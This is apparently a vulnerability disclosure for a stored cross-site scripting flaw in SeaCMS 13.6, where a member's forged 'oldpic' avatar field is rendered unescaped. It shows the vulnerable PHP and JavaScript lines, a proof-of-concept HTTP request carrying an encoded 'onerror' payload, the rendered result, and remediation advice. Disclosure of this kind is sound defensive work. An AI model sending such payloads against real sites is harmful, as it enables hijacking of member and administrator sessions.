# SeaCMS 13.6 Member `oldpic` Stored Cross-Site Scripting

## Submission Fields

- Vendor: SeaCMS
- Product: SeaCMS
- Affected version: 13.6, verified
- Component: `member.php`, `comment/api/index.php`, `comment/js/base.js`, `admin/templets/admin_members.htm`
- Vulnerability class: Stored Cross-Site Scripting
- CWE: CWE-79
- Suggested CVSS v3.1: 5.4, `CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`
- Authentication required: Low-privileged member
- User interaction: Required for XSS trigger
- Remote attack vector: Yes

## Description

SeaCMS 13.6 allows an authenticated member to submit a forged `oldpic` value during profile update. If no new avatar is uploaded, the server trusts `oldpic` and stores it in `sea_member.pic`. The stored value is later rendered into image `src` attributes in member/admin pages and is also returned by the comment API as `upic`.

## Root Cause

`seacms/member.php` stores client-controlled `oldpic` when no new avatar is uploaded:

```php
if($path2 ==""){$path2=$oldpic;}
```

The value is then written into `sea_member.pic` and later rendered without attribute encoding:

```php
<img src="../<?php echo $row['pic'] ?>" ...>
```

The comment front-end also concatenates `upic` into HTML:

```javascript
htmlstr.push("<div class=\"row\"><div id=\"aface\" ><img src=\"/"+tmp1.upic+"\"></div>");
```

## Proof of Concept

As a normal authenticated member, submit a profile update with a crafted `oldpic` and no uploaded avatar:

```http
POST /member.php?action=chgpwdsubmit HTTP/1.1
Host: <target>
Cookie: PHPSESSID=<member-session>
Content-Type: application/x-www-form-urlencoded

oldpwd=<current-password>&newpwd=&newpwd2=&email=audit@example.com&nickname=audit&oldpic=x%22%20onerror%3D%22document.documentElement.setAttribute(String.fromCharCode(100,97,116,97,45,99,48,48,50),String.fromCharCode(111,107))%22%20a%3D%22
```

Then open the member page or an admin member edit page that renders the avatar.

## Observed Result

The member page rendered the stored value as an executable image attribute:

```html
<img src="x" onerror="document.documentElement.setAttribute(...)" a="" ...>
```

The comment API also returned the attacker-controlled `upic` value for comments by the same member.

## Expected Result

The server should not trust a client-supplied hidden field as the stored avatar path, and user-controlled values should not be inserted into HTML attributes without encoding.

## Remediation

- Do not accept `oldpic` from the client as the authoritative old avatar path. Read the old value from the database.
- Restrict avatar paths to a canonicalized path under `uploads/user/`.
- Escape member fields with `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` before inserting into HTML attributes.
- Return comment data with `json_encode()` instead of manual JSON string concatenation.